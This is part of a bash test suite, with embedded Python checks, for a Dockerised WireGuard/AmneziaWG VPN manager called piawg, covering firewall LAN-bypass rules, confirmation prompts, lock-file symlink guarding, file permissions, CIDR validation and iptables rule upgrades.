SCOPE_IPT_STATE="$M4_ST" PATH="$SCOPE_BIN:$PATH" PIAWG_DIR="$M4_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 "$PIAWG_BIN" --internal-lan-apply
python3 - "$M4_ST" << 'PY' || fail "M-4: PIAWG_LAN_BYPASS 198.51.100.0/24 not blocked in PIAWG_LAN_awg0 or missing allow rule"
import json, sys
st = json.load(open(sys.argv[1]))
lan_chain = st["filter"].get("PIAWG_LAN_awg0", [])
assert any("-d 198.51.100.0/24" in r and "-j REJECT" in r for r in lan_chain), f"Missing REJECT for 198.51.100.0/24: {lan_chain}"
assert any("-d 198.51.100.50/32" in r and "--dport 443" in r and "-j RETURN" in r for r in lan_chain), f"Missing RETURN for 198.51.100.50:443: {lan_chain}"
PY
pass "[LAN/M-4] Merge PIAWG_LAN_BYPASS into private IPv4 nets (block WAN-only, allow -lan -allow)"

# [M-5] Non-TTY exit 1 when -y or target args omitted, and unified ^[Yy]([Ee][Ss])?$ confirmation
M5_DIR="$TMP_ROOT/audit_m5"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$M5_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$M5_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -a m5a -y >/dev/null
PIAWG_DIR="$M5_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -a m5b -y >/dev/null
PIAWG_DIR="$M5_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -off m5b -y >/dev/null
# Add ULA prefix to test -sync -ipv6 -all without -y
sed -i 's|^Address = 10\.8\.1\.1/24$|Address = 10.8.1.1/24, fd42:5555:1111::1/64|' "$M5_DIR/awg0.conf"
PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$M5_DIR" "$PIAWG_BIN" -bk >/dev/null

for cmd_spec in "-r m5a" "-off m5a" "-on m5b" "-rs 1" "-sync -ipv6 -all" "-qr" "-s" "-off" "-on" "-r" "-sync -ipv6"; do
  m5_rc=0
  # shellcheck disable=SC2086
  m5_out=$(PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$M5_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" $cmd_spec </dev/null 2>&1) || m5_rc=$?
  (( m5_rc == 1 )) || fail "M-5: non-TTY 'piawg $cmd_spec' exited $m5_rc (expected 1): $m5_out"
done

# Unified [y/N] accepts 'yes' / 'YES' interactively in PTY for -off, -on, -sync -ipv6 -all, -r
python3 - "$PIAWG_BIN" "$M5_DIR" "$MOCK_AWG" << 'PY' || fail "M-5: unified ^[Yy]([Ee][Ss])?$ confirmation failed"
import os, pty, select, subprocess, sys, time
piawg, m5_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({"PIAWG_DIR": m5_dir, "PIAWG_NO_SUDO": "1", "PIAWG_SKIP_SYNC": "1", "REAL_AWG": mock_awg})

def run_confirm(args, reply):
    m_fd, s_fd = pty.openpty()
    proc = subprocess.Popen([piawg] + args, stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True)
    os.close(s_fd)
    buf = b""
    sent = False
    deadline = time.monotonic() + 8.0
    while time.monotonic() < deadline:
        r, _, _ = select.select([m_fd], [], [], 0.1)
        if r:
            try:
                chunk = os.read(m_fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
            if not sent and b"[y/N]" in buf:
                os.write(m_fd, reply)
                sent = True
        elif proc.poll() is not None:
            break
    os.close(m_fd)
    rc = proc.wait(timeout=5)
    return rc, buf.decode("utf-8", errors="replace")

rc, out = run_confirm(["-off", "m5a"], b"yes\r")
assert rc == 0 and "Successfully disabled m5a" in out, f"-off 'yes' failed: rc={rc}\n{out}"
rc, out = run_confirm(["-on", "m5a"], b"YES\r")
assert rc == 0 and "Successfully enabled m5a" in out, f"-on 'YES' failed: rc={rc}\n{out}"
rc, out = run_confirm(["-sync", "-ipv6", "-all"], b"Yes\r")
assert rc == 0 and "Backfilled IPv6" in out or "Updated" in out or "m5a" in out, f"-sync -ipv6 'Yes' failed: rc={rc}\n{out}"
rc, out = run_confirm(["-r", "m5a"], b"yes\r")
assert rc == 0 and "Successfully deleted m5a" in out, f"-r 'yes' failed: rc={rc}\n{out}"
PY
pass "[CLI/TTY] Exit 1 in non-TTY mode for missing -y/targets and unify yes/no confirmation parsing"

# [M-6] Lock ordering (prompt before acquire_lock + re-validate under lock) & symlink guard on .piawg.lock
M6_DIR="$TMP_ROOT/audit_m6"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$M6_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$M6_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -a m6cli -y >/dev/null

# Symlink guard on $DIR/.piawg.lock
rm -f "$M6_DIR/.piawg.lock"
ln -s "$TMP_ROOT/m6_symlink_target" "$M6_DIR/.piawg.lock"
m6_sym_rc=0
m6_sym_out=$(PIAWG_DIR="$M6_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -a m6new -y 2>&1) || m6_sym_rc=$?
(( m6_sym_rc == 1 )) || fail "M-6: symlinked .piawg.lock did not exit 1 (rc=$m6_sym_rc)"
echo "$m6_sym_out" | grep -qi "symlinked lock file" || fail "M-6: symlinked .piawg.lock missing error message: $m6_sym_out"
[[ ! -e "$TMP_ROOT/m6_symlink_target" ]] || fail "M-6: symlinked .piawg.lock created target file!"
rm -f "$M6_DIR/.piawg.lock"

# Prompt before acquire_lock & re-validate state under lock
python3 - "$PIAWG_BIN" "$M6_DIR" "$MOCK_AWG" << 'PY' || fail "M-6: prompt-before-lock or under-lock re-validation failed"
import fcntl, os, pty, select, subprocess, sys, time
piawg, m6_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({"PIAWG_DIR": m6_dir, "PIAWG_NO_SUDO": "1", "PIAWG_SKIP_SYNC": "1", "REAL_AWG": mock_awg, "PIAWG_LOCK_TIMEOUT": "2"})

# Hold exclusive lock on .piawg.lock -> prompt must appear immediately and 'n' must exit 0 without blocking on lock
lock_fd = open(os.path.join(m6_dir, ".piawg.lock"), "w")
fcntl.flock(lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
try:
    m_fd, s_fd = pty.openpty()
    proc = subprocess.Popen([piawg, "-off", "m6cli"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True)
    os.close(s_fd)
    buf = b""
    prompted = False
    deadline = time.monotonic() + 4.0
    while time.monotonic() < deadline:
        r, _, _ = select.select([m_fd], [], [], 0.1)
        if r:
            try:
                chunk = os.read(m_fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
            if not prompted and b"[y/N]" in buf:
                prompted = True
                os.write(m_fd, b"n\r")
        elif proc.poll() is not None:
            break
    os.close(m_fd)
    rc = proc.wait(timeout=4)
    assert prompted and rc == 0, f"Prompt blocked on lock or non-zero rc={rc}: {buf.decode('utf-8', 'replace')}"
finally:
    fcntl.flock(lock_fd, fcntl.LOCK_UN)
    lock_fd.close()

# Re-validation under lock: while paused at [y/N] of -off m6cli, disable m6cli externally, then answer 'y'
m_fd, s_fd = pty.openpty()
proc = subprocess.Popen([piawg, "-off", "m6cli"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True)
os.close(s_fd)
buf = b""
sent = False
deadline = time.monotonic() + 8.0
while time.monotonic() < deadline:
    r, _, _ = select.select([m_fd], [], [], 0.1)
    if r:
        try:
            chunk = os.read(m_fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        buf += chunk
        if not sent and b"[y/N]" in buf:
            subprocess.run([piawg, "-off", "m6cli", "-y"], env=env, check=True, stdout=subprocess.DEVNULL)
            os.write(m_fd, b"y\r")
            sent = True
    elif proc.poll() is not None:
        break
os.close(m_fd)
rc = proc.wait(timeout=5)
text = buf.decode("utf-8", errors="replace")
assert rc == 0 and "already disabled" in text, f"Under-lock re-validation failed: rc={rc}\n{text}"
PY
pass "[CLI/Lock] Prompt before acquire_lock, re-validate under lock, and guard .piawg.lock symlinks"

# [L-1] Paged cmd_show (-s) in alt-screen on 24-row terminal with 0600 temp file unlinked on exit
L1_DIR="$TMP_ROOT/audit_l1"
L1_TMP="$TMP_ROOT/audit_l1_tmp"
mkdir -p "$L1_TMP"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$L1_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$L1_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -a l1tall -y >/dev/null
# Pad client config with extra comment lines so it exceeds 24 rows
for i in $(seq 1 30); do echo "# tall-line-${i}" >> "$L1_DIR/configs/l1tall.conf"; done
python3 - "$PIAWG_BIN" "$L1_DIR" "$L1_TMP" << 'PY' || fail "L-1: cmd_show alt-screen paging or temp cleanup failed"
import fcntl, glob, os, pty, select, struct, subprocess, sys, termios, time
piawg, l1_dir, l1_tmp = sys.argv[1:4]
env = os.environ.copy()
env.update({
    "PIAWG_DIR": l1_dir,
    "PIAWG_NO_SUDO": "1",
    "PIAWG_SKIP_SYNC": "1",
    "TMPDIR": l1_tmp,
    "TERM": "xterm-256color",
    "_PIAWG_ALT_SCREEN_INHERITED": "1",
    "LINES": "24",
    "COLUMNS": "80",
})
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 24, 80, 0, 0))
proc = subprocess.Popen([piawg, "-s", "l1tall"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True)
os.close(s_fd)
buf = b""
sent = False
deadline = time.monotonic() + 8.0
while time.monotonic() < deadline:
    r, _, _ = select.select([m_fd], [], [], 0.1)
    if r:
        try:
            chunk = os.read(m_fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        buf += chunk
        if not sent and b"Up/Down Scroll" in buf:
            os.write(m_fd, b"\r")
            sent = True
    elif proc.poll() is not None:
        break
os.close(m_fd)
rc = proc.wait(timeout=5)
text = buf.decode("utf-8", errors="replace")
assert rc == 0 and "Up/Down Scroll" in text, f"L-1 pager did not activate: rc={rc}\n{text}"
leaked = glob.glob(os.path.join(l1_tmp, "piawg-show.*"))
assert not leaked, f"L-1 leaked temp files: {leaked}"
PY
pass "[UI/Show] Page tall configs in alt-screen during -s and unlink 0600 temp file"

# [L-2] Root scratch dir (/run) ignoring TMPDIR & piawg-stat os.umask(0o077) for WAL/SHM 0600
grep -q 'export TMPDIR="/run"' "$PIAWG_BIN" || fail "L-2: bin/piawg does not set TMPDIR=/run under EUID==0"
grep -q '_piawg_scratch_dir()' "$PIAWG_BIN" || fail "L-2: bin/piawg missing _piawg_scratch_dir helper"
! grep -q 'mktemp /tmp/piawg-menu-cancel' "$PIAWG_BIN" || fail "L-2: bin/piawg still hardcodes /tmp/piawg-menu-cancel"
grep -q 'os.umask(0o077)' "$ROOT_DIR/bin/piawg-stat" || fail "L-2: bin/piawg-stat missing os.umask(0o077)"

L2_DIR="$TMP_ROOT/audit_l2"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$L2_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
(
  umask 0022
  "$ROOT_DIR/bin/piawg-stat" --poll-once --db "$L2_DIR/traffic.db" --dir "$L2_DIR" --iface awg0 --conf "$L2_DIR/awg0.conf" --awg "$MOCK_AWG" >/dev/null
)
[[ "$(stat -c '%a' "$L2_DIR/traffic.db")" == "600" ]] || fail "L-2: traffic.db mode is not 600 (got $(stat -c '%a' "$L2_DIR/traffic.db"))"
for suffix in "-wal" "-shm"; do
  if [[ -f "$L2_DIR/traffic.db${suffix}" ]]; then
    [[ "$(stat -c '%a' "$L2_DIR/traffic.db${suffix}")" == "600" ]] || fail "L-2: traffic.db${suffix} mode is not 600 (got $(stat -c '%a' "$L2_DIR/traffic.db${suffix}"))"
  fi
done
pass "[Security/Perms] Harden root /run scratch dir and enforce 0600 SQLite/WAL/SHM permissions in piawg-stat"

# [L-3] Dockerfile pinned Go minor tag + upstream refs, docker-compose security_opt & verify_awg_reload IPv6 filter
grep -qE '^FROM --platform=\$BUILDPLATFORM golang:[0-9]+\.[0-9]+-bookworm AS go-builder$' "$ROOT_DIR/Dockerfile" || \
  fail "L-3: Dockerfile golang builder not pinned to specific minor tag"
grep -qE '^FROM debian:bookworm-slim' "$ROOT_DIR/Dockerfile" || \
  fail "L-3: Dockerfile should keep debian:bookworm-slim floating for security updates"
grep -qE '^ARG AWG_GO_REF=(v[0-9]|[0-9a-f]{7,40})' "$ROOT_DIR/Dockerfile" || \
  fail "L-3: Dockerfile AWG_GO_REF not pinned to explicit tag/SHA"
grep -qE '^ARG AWG_TOOLS_REF=(v[0-9]|[0-9a-f]{7,40})' "$ROOT_DIR/Dockerfile" || \
  fail "L-3: Dockerfile AWG_TOOLS_REF not pinned to explicit tag/SHA"
grep -q 'no-new-privileges:true' "$ROOT_DIR/docker-compose.yml" || \
  fail "L-3: docker-compose.yml missing no-new-privileges:true"
grep -q 'PIAWG_LIVE_V6_FILTER="\$reload_v6_filter"' "$PIAWG_BIN" || \
  fail "L-3: verify_awg_reload() missing PIAWG_LIVE_V6_FILTER"
pass "[Hardening] Verify Dockerfile Go minor pin, compose no-new-privileges, and IPv6 reload verification"

# [M-4 alignment] Consistent PIAWG_LAN_BYPASS CIDR validation across entrypoint.sh and bin/piawg
M4A_DIR="$TMP_ROOT/audit_m4_align"
m4a_init_out=$(
  PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" \
    PIAWG_LAN_BYPASS="198.051.100.0/24, 203.0.113.0 /24, 0.0.0.0/0, 198.51.100.0/24" \
    PIAWG_DIR="$M4A_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$m4a_init_out" | grep -q "Skipping invalid CIDR '198.051.100.0/24'" || fail "M-4 align: entrypoint did not warn on leading-zero octet CIDR: $m4a_init_out"
echo "$m4a_init_out" | grep -q "Skipping invalid CIDR '203.0.113.0 /24'" || fail "M-4 align: entrypoint did not warn on inner-whitespace CIDR: $m4a_init_out"
echo "$m4a_init_out" | grep -q "Skipping invalid CIDR '0.0.0.0/0'" || fail "M-4 align: entrypoint did not warn on /0 CIDR: $m4a_init_out"
! grep -q "203.0.113.0/24 -j RETURN" "$M4A_DIR/awg0.conf" || fail "M-4 align: entrypoint installed NAT bypass for inner-whitespace CIDR"
! grep -q "0.0.0.0/0 -j RETURN" "$M4A_DIR/awg0.conf" || fail "M-4 align: entrypoint installed NAT bypass for /0 CIDR"
grep -q "198.51.100.0/24 -j RETURN" "$M4A_DIR/awg0.conf" || fail "M-4 align: entrypoint dropped valid 198.51.100.0/24 CIDR"

PIAWG_DIR="$M4A_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -a m4acli -y >/dev/null 2>&1
PIAWG_DIR="$M4A_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -lan -default deny -y >/dev/null 2>&1
m4a_err=$(PIAWG_DIR="$M4A_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -lan -allow m4acli 198.51.100.50:443/tcp 2>&1 >/dev/null) || \
  fail "M-4 align: bin/piawg rejected valid 198.51.100.50:443/tcp"
echo "$m4a_err" | grep -q "Skipping invalid CIDR '198.051.100.0/24'" || fail "M-4 align: bin/piawg did not warn on leading-zero octet CIDR: $m4a_err"
echo "$m4a_err" | grep -q "Skipping invalid CIDR '203.0.113.0 /24'" || fail "M-4 align: bin/piawg did not warn on inner-whitespace CIDR: $m4a_err"
if PIAWG_DIR="$M4A_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -lan -allow m4acli 203.0.113.5 &>/dev/null; then
  fail "M-4 align: bin/piawg accepted target from malformed inner-whitespace CIDR 203.0.113.0 /24"
fi
pass "[LAN/M-4] Reject malformed PIAWG_LAN_BYPASS CIDRs with warnings in both entrypoint.sh and bin/piawg"

# 47. Firewall/Concurrency: multi-instance host-mode hardening (-w 5 lock wait, pre--w upgrade, unique probe chains)
CONC_DIR="$TMP_ROOT/host_conc_upgrade"
CONC_BIN="$TMP_ROOT/host_conc_bin"
CONC_V6_LOG="$TMP_ROOT/host_conc_v6.log"
mkdir -p "$CONC_DIR/keys" "$CONC_DIR/configs" "$CONC_BIN"
echo "sPRIVATEKEY0000000000000000000000000000000=" > "$CONC_DIR/keys/server_priv"
echo "sPUBLICKEY00000000000000000000000000000000=" > "$CONC_DIR/keys/server_pub"

# Pre--w 5 awg0.conf (NAT + TCPMSS + IPv6 REJECT)
cat > "$CONC_DIR/awg0.conf" << 'EOF'
[Interface]
Address = 10.8.1.1/24, fd00:10:8:1::1/64
ListenPort = 443
MTU = 1280
PrivateKey = sPRIVATEKEY0000000000000000000000000000000=
PostUp = iptables -C FORWARD -o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT 2>/dev/null || iptables -A FORWARD -o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT; iptables -C FORWARD -i %i -j ACCEPT 2>/dev/null || iptables -A FORWARD -i %i -j ACCEPT; iptables -t nat -C POSTROUTING -s 10.8.1.0/24 ! -o %i -j MASQUERADE 2>/dev/null || iptables -t nat -A POSTROUTING -s 10.8.1.0/24 ! -o %i -j MASQUERADE
PostDown = while iptables -D FORWARD -o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT 2>/dev/null; do :; done; while iptables -D FORWARD -i %i -j ACCEPT 2>/dev/null; do :; done; while iptables -t nat -D POSTROUTING -s 10.8.1.0/24 ! -o %i -j MASQUERADE 2>/dev/null; do :; done
PostUp = iptables -C FORWARD -o %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu 2>/dev/null || iptables -I FORWARD 1 -o %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu; iptables -C FORWARD -i %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu 2>/dev/null || iptables -I FORWARD 1 -i %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu
PostDown = while iptables -D FORWARD -i %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu 2>/dev/null; do :; done; while iptables -D FORWARD -o %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu 2>/dev/null; do :; done
PostUp = ip6tables -C FORWARD -i %i -j REJECT --reject-with icmp6-adm-prohibited 2>/dev/null || ip6tables -I FORWARD 1 -i %i -j REJECT --reject-with icmp6-adm-prohibited
PostDown = while ip6tables -D FORWARD -i %i -j REJECT --reject-with icmp6-adm-prohibited 2>/dev/null; do :; done
EOF
chmod 600 "$CONC_DIR/awg0.conf"

cat > "$CONC_BIN/ip6tables" << EOF
#!/bin/bash
echo "ip6tables \$*" >> "$CONC_V6_LOG"
exit 0
EOF
chmod +x "$CONC_BIN/ip6tables"

# Upgrade existing pre--w 5 config in host mode
PATH="$CONC_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$CONC_DIR" PIAWG_HOST="vpn.example.com" \
  PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null

# Verify every PostUp/PostDown iptables/ip6tables command now uses -w 5 and zero duplicates exist
[[ $(grep -c '^PostUp = .*MASQUERADE' "$CONC_DIR/awg0.conf") -eq 1 ]] || fail "conc: duplicate NAT PostUp after pre--w upgrade"
[[ $(grep -c '^PostDown = .*MASQUERADE' "$CONC_DIR/awg0.conf") -eq 1 ]] || fail "conc: duplicate NAT PostDown after pre--w upgrade"
[[ $(grep -c '^PostUp = .*--clamp-mss-to-pmtu' "$CONC_DIR/awg0.conf") -eq 1 ]] || fail "conc: duplicate TCPMSS PostUp after pre--w upgrade"
[[ $(grep -c '^PostDown = .*--clamp-mss-to-pmtu' "$CONC_DIR/awg0.conf") -eq 1 ]] || fail "conc: duplicate TCPMSS PostDown after pre--w upgrade"
[[ $(grep -c '^PostUp = .*icmp6-adm-prohibited' "$CONC_DIR/awg0.conf") -eq 1 ]] || fail "conc: duplicate IPv6 PostUp after pre--w upgrade"
[[ $(grep -c '^PostDown = .*icmp6-adm-prohibited' "$CONC_DIR/awg0.conf") -eq 1 ]] || fail "conc: duplicate IPv6 PostDown after pre--w upgrade"
if grep -E '^Post(Up|Down) = ' "$CONC_DIR/awg0.conf" | grep -qE 'ip6?tables[[:space:]]+-[^w]'; then
  fail "conc: upgraded PostUp/PostDown still has iptables/ip6tables call without -w 5"
fi
grep -q '^PostUp = iptables -w 5 -C FORWARD -o %i .*iptables -w 5 -t nat -A POSTROUTING -s 10.8.1.0/24 ! -o %i -j MASQUERADE$' "$CONC_DIR/awg0.conf" || \
  fail "conc: upgraded NAT PostUp missing -w 5"
grep -q '^PostUp = iptables -w 5 -C FORWARD -o %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu' "$CONC_DIR/awg0.conf" || \
  fail "conc: upgraded TCPMSS PostUp missing -w 5"
grep -q '^PostUp = ip6tables -w 5 -C FORWARD -i %i -j REJECT --reject-with icmp6-adm-prohibited' "$CONC_DIR/awg0.conf" || \
  fail "conc: upgraded IPv6 PostUp missing -w 5"

# Verify probe_chain uses -w 5, incorporates $IFACE and $$, and stays within 28-char iptables limit even for 15-char $IFACE
probe_ch_awg0=$(awk '$2=="-w" && $3=="5" && $4=="-N"{print $5; exit}' "$CONC_V6_LOG")
[[ "$probe_ch_awg0" =~ ^PWG6_awg0_[0-9]+$ ]] || fail "conc: unexpected probe_chain for awg0 (got: '$probe_ch_awg0')"
(( ${#probe_ch_awg0} <= 28 )) || fail "conc: probe_chain '$probe_ch_awg0' exceeds 28-char iptables limit"
grep -q "ip6tables -w 5 -F ${probe_ch_awg0}$" "$CONC_V6_LOG" || fail "conc: probe_chain not flushed with -w 5"
grep -q "ip6tables -w 5 -X ${probe_ch_awg0}$" "$CONC_V6_LOG" || fail "conc: probe_chain not deleted with -w 5"

# Run second instance with max-length 15-char PIAWG_IFACE and verify distinct, <=28-char probe_chain
CONC_DIR2="$TMP_ROOT/host_conc_iface15"
CONC_V6_LOG2="$TMP_ROOT/host_conc_v6_2.log"
cat > "$CONC_BIN/ip6tables" << EOF
#!/bin/bash
echo "ip6tables \$*" >> "$CONC_V6_LOG2"
exit 0
EOF
chmod +x "$CONC_BIN/ip6tables"
PATH="$CONC_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_TEST_NET_MODE="host" PIAWG_IFACE="awg_12345678901" PIAWG_DIR="$CONC_DIR2" \
  PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
probe_ch_15=$(awk '$2=="-w" && $3=="5" && $4=="-N"{print $5; exit}' "$CONC_V6_LOG2")
[[ "$probe_ch_15" =~ ^PWG6_awg_12345678901_[0-9]+$ ]] || fail "conc: unexpected probe_chain for 15-char iface (got: '$probe_ch_15')"
(( ${#probe_ch_15} <= 28 )) || fail "conc: 15-char iface probe_chain '$probe_ch_15' exceeds 28-char iptables limit (len=${#probe_ch_15})"
[[ "$probe_ch_awg0" != "$probe_ch_15" ]] || fail "conc: probe_chain collided across instances"

# Verify piawg -d cleanly evaluates upgraded -w 5 PostUp/PostDown rules
conc_dbg_out=$(
  PATH="$OBFS_BIN:$PATH" PIAWG_DIR="$CONC_DIR" PIAWG_NO_SUDO=1 "$PIAWG_BIN" -d 2>&1 || true
)
echo "$conc_dbg_out" | grep -q "NAT Masquerade/SNAT rule detected (scoped: 10.8.1.0/24)" || \
  fail "conc: piawg -d did not recognize upgraded -w 5 NAT rule: $conc_dbg_out"
echo "$conc_dbg_out" | grep -q "Scoped FORWARD & bidirectional TCPMSS rules active (awg0)" || \
  fail "conc: piawg -d did not recognize upgraded -w 5 FORWARD/TCPMSS rules: $conc_dbg_out"

pass "[Firewall/Concurrency] Harden multi-instance host mode (-w 5 lock wait, pre--w upgrade, unique <=28-char probe chains, and -d)"

echo ""
echo "ALL DOCKER TESTS PASSED!"
